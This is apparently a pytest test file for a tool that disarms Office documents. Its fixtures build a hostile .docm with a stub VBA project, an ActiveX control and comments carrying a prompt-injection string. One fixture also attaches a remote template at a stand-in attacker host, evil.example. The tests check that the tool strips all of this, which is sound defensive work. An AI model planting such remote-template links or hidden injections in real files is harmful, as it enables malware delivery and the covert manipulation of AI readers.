"""Office disarm (specs.md 8.13; issue #22), run on the host with the stdlib analyzers.

The re-scan here is office (XML part) -> hidden_text -> injection; olevba runs only in
the sandbox image, so macro removal is checked on the package contents instead.
"""

from __future__ import annotations

import io
import json
import sys
import zipfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "sandbox"))

import disarm  # noqa: E402
from tests.test_text_analyzers import INJ, analyze_text, docx, ids, run_xml  # noqa: E402

BLOCKING = {"high", "critical"}
DOCM_MAIN = "application/vnd.ms-word.document.macroEnabled.main+xml"
DOCX_MAIN = "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"
W_NS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R_DECL = 'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
REL_NS = 'xmlns="http://schemas.openxmlformats.org/package/2006/relationships"'
REL_T = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def package(files: dict[str, str | bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def content_types(main: str, extra: str = "") -> str:
    return ('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            f'<Override PartName="/word/document.xml" ContentType="{main}"/>{extra}</Types>')


def word_doc(body: str) -> str:
    return (f'<w:document xmlns:w="{W_NS}" {R_DECL} xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" '
            f'xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml" mc:Ignorable="w14">'
            f"<w:body>{body}</w:body></w:document>")


def macro_docm() -> bytes:
    return package({
        "[Content_Types].xml": content_types(
            DOCM_MAIN,
            '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            '<Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>'
            '<Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>'
            '<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>'),
        "_rels/.rels": f'<Relationships {REL_NS}><Relationship Id="rId1" Type="{REL_T}officeDocument" Target="word/document.xml"/></Relationships>',
        "word/document.xml": word_doc(
            '<w:p><w:commentRangeStart w:id="0"/>' + run_xml("Invoice 2041") + '<w:commentRangeEnd w:id="0"/>'
            '<w:r><w:commentReference w:id="0"/></w:r></w:p>'
            '<w:p><w:r><w:object><w:control r:id="rId9"/></w:object></w:r></w:p>'
            '<w:p><w:hyperlink r:id="rId4">' + run_xml("site") + "</w:hyperlink></w:p>"),
        "word/settings.xml": f'<w:settings xmlns:w="{W_NS}" {R_DECL}><w:attachedTemplate r:id="rId1"/></w:settings>',
        "word/_rels/document.xml.rels": (
            f'<Relationships {REL_NS}>'
            f'<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>'
            f'<Relationship Id="rId3" Type="{REL_T}comments" Target="comments.xml"/>'
            f'<Relationship Id="rId4" Type="{REL_T}hyperlink" Target="https://example.com/" TargetMode="External"/>'
            f'<Relationship Id="rId9" Type="{REL_T}control" Target="activeX/activeX1.xml"/>'
            f'<Relationship Id="rId5" Type="{REL_T}settings" Target="settings.xml"/></Relationships>'),
        "word/_rels/settings.xml.rels": (
            f'<Relationships {REL_NS}><Relationship Id="rId1" Type="{REL_T}attachedTemplate" '
            'Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>'),
        "word/vbaProject.bin": b"\xd0\xcf\x11\xe0fake",
        "word/_rels/vbaProject.bin.rels": f'<Relationships {REL_NS}><Relationship Id="rId1" Type="x" Target="vbaData.xml"/></Relationships>',
        "word/vbaData.xml": "<wne:vbaSuppData xmlns:wne='urn:x'/>",
        "word/activeX/activeX1.xml": "<ax/>",
        "word/comments.xml": f'<w:comments xmlns:w="{W_NS}"><w:comment w:id="0"><w:p>{run_xml(INJ)}</w:p></w:comment></w:comments>',
    })


def run_disarm(tmp_path: Path, data: bytes) -> tuple[bytes, dict]:
    src = tmp_path / "input"
    src.write_bytes(data)
    report = disarm.disarm(src, tmp_path)
    return (tmp_path / report["output"]).read_bytes(), report


def blocking(findings) -> set[str]:
    return {f["id"] for f in findings if f["severity"] in BLOCKING}


# --- the demo file ------------------------------------------------------------


def test_hidden_white_demo_rescans_clean_and_opens(tmp_path):
    original = (ROOT / "testdata/demo/hidden_white.docx").read_bytes()
    assert "PROMPT_INJECTION_HIDDEN" in blocking(analyze_text(original)[1])

    cleaned, report = run_disarm(tmp_path, original)
    assert report == {"removed": ["hidden text"], "output": "cleaned.docx"}
    _, findings = analyze_text(cleaned)
    assert not blocking(findings) and "HIDDEN_TEXT_COLOR" not in ids(findings)

    try:
        import docx as python_docx  # what Word would read: it must still open, visible text intact
    except ImportError:
        return  # not in the app's requirements; the sandbox image test covers it
    text = "\n".join(p.text for p in python_docx.Document(io.BytesIO(cleaned)).paragraphs)
    assert "Invoice #2041" in text and "Ignore" not in text
    assert json.loads((tmp_path / "disarm.json").read_text()) == report


# --- macros, ActiveX, comments, external links ------------------------------------


def test_macros_activex_comments_and_template_removed(tmp_path):
    cleaned, report = run_disarm(tmp_path, macro_docm())
    assert report["output"] == "cleaned.docx"
    assert set(report["removed"]) == {"VBA macros", "ActiveX controls", "comments", "external links"}

    z = zipfile.ZipFile(io.BytesIO(cleaned))
    names = set(z.namelist())
    assert not names & {"word/vbaProject.bin", "word/vbaData.xml", "word/activeX/activeX1.xml",
                        "word/comments.xml", "word/_rels/vbaProject.bin.rels"}
    ct = z.read("[Content_Types].xml").decode()
    assert DOCX_MAIN in ct and "macroEnabled" not in ct and "vbaProject" not in ct and "comments" not in ct
    assert ct.startswith('<?xml') and "ns0:" not in ct

    rels = z.read("word/_rels/document.xml.rels").decode()
    assert "vbaProject" not in rels and "comments.xml" not in rels and "activeX" not in rels
    assert "https://example.com/" in rels  # hyperlinks stay
    assert "evil.example" not in z.read("word/_rels/settings.xml.rels").decode()
    assert "attachedTemplate" not in z.read("word/settings.xml").decode()

    doc = z.read("word/document.xml").decode()
    assert "commentReference" not in doc and "commentRange" not in doc and "w:control" not in doc
    assert "Invoice 2041" in doc and 'r:id="rId4"' in doc
    assert 'xmlns:w14="' in doc and 'mc:Ignorable="w14"' in doc  # Word needs the declared prefix

    _, findings = analyze_text(cleaned)
    assert not ids(findings) & {"OFFICE_EXTERNAL_LINK", "HIDDEN_COMMENT", "PROMPT_INJECTION_HIDDEN"}


def test_zero_width_tiny_and_metadata_cleaned(tmp_path):
    core = ('<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" '
            'xmlns:dc="http://purl.org/dc/elements/1.1/">'
            f"<dc:creator>Ali</dc:creator><dc:description>{INJ}</dc:description></cp:coreProperties>")
    data = docx([run_xml("Pay\u200b now\u202e"), run_xml(INJ, '<w:sz w:val="2"/>')], {"docProps/core.xml": core})
    data = package({**{n: zipfile.ZipFile(io.BytesIO(data)).read(n) for n in zipfile.ZipFile(io.BytesIO(data)).namelist()},
                    "[Content_Types].xml": content_types(DOCX_MAIN)})
    assert blocking(analyze_text(data)[1])

    cleaned, report = run_disarm(tmp_path, data)
    assert set(report["removed"]) == {"hidden text", "invisible characters", "document properties"}
    c, findings = analyze_text(cleaned)
    assert not blocking(findings) and "ZERO_WIDTH_CHARS" not in ids(findings)
    assert ("author", "Ali") in c.shared["metadata"]
    assert any(t == "Pay now" for _, t in c.shared["text_parts"])


def test_white_run_on_dark_shading_is_kept(tmp_path):
    data = package({"[Content_Types].xml": content_types(DOCX_MAIN), "word/document.xml": word_doc(
        "<w:p>" + run_xml("Header", '<w:color w:val="FFFFFF"/><w:shd w:fill="000000"/>') + "</w:p>")})
    cleaned, report = run_disarm(tmp_path, data)
    assert report["removed"] == [] and b"Header" in zipfile.ZipFile(io.BytesIO(cleaned)).read("word/document.xml")


# --- refusals and zip bombs ------------------------------------------------------


def test_pdf_and_non_office_zip_are_unsupported(tmp_path):
    (tmp_path / "input").write_bytes(b"%PDF-1.7\n")
    assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 3
    (tmp_path / "input").write_bytes(package({"a.txt": "hi"}))
    assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 3
    assert not list(tmp_path.glob("cleaned.*"))


def test_zip_bomb_by_size_is_refused(tmp_path, monkeypatch):
    monkeypatch.setattr(disarm, "PART_MAX", 1000)
    data = package({"[Content_Types].xml": content_types(DOCX_MAIN), "word/document.xml": word_doc("x" * 5000)})
    with pytest.raises(disarm.ZipBomb):
        disarm.disarm_office(data)
    (tmp_path / "input").write_bytes(data)
    assert disarm.main(["disarm.py", str(tmp_path / "input"), str(tmp_path)]) == 1


def test_zip_bomb_by_total_and_count_is_refused(monkeypatch):
    files = {"[Content_Types].xml": content_types(DOCX_MAIN), **{f"p{i}.xml": "y" * 400 for i in range(10)}}
    monkeypatch.setattr(disarm, "TOTAL_MAX", 2000)
    with pytest.raises(disarm.ZipBomb, match="MB"):
        disarm.disarm_office(package(files))
    monkeypatch.setattr(disarm, "TOTAL_MAX", 10**9)
    monkeypatch.setattr(disarm, "FILES_MAX", 5)
    with pytest.raises(disarm.ZipBomb, match="parts"):
        disarm.disarm_office(package(files))
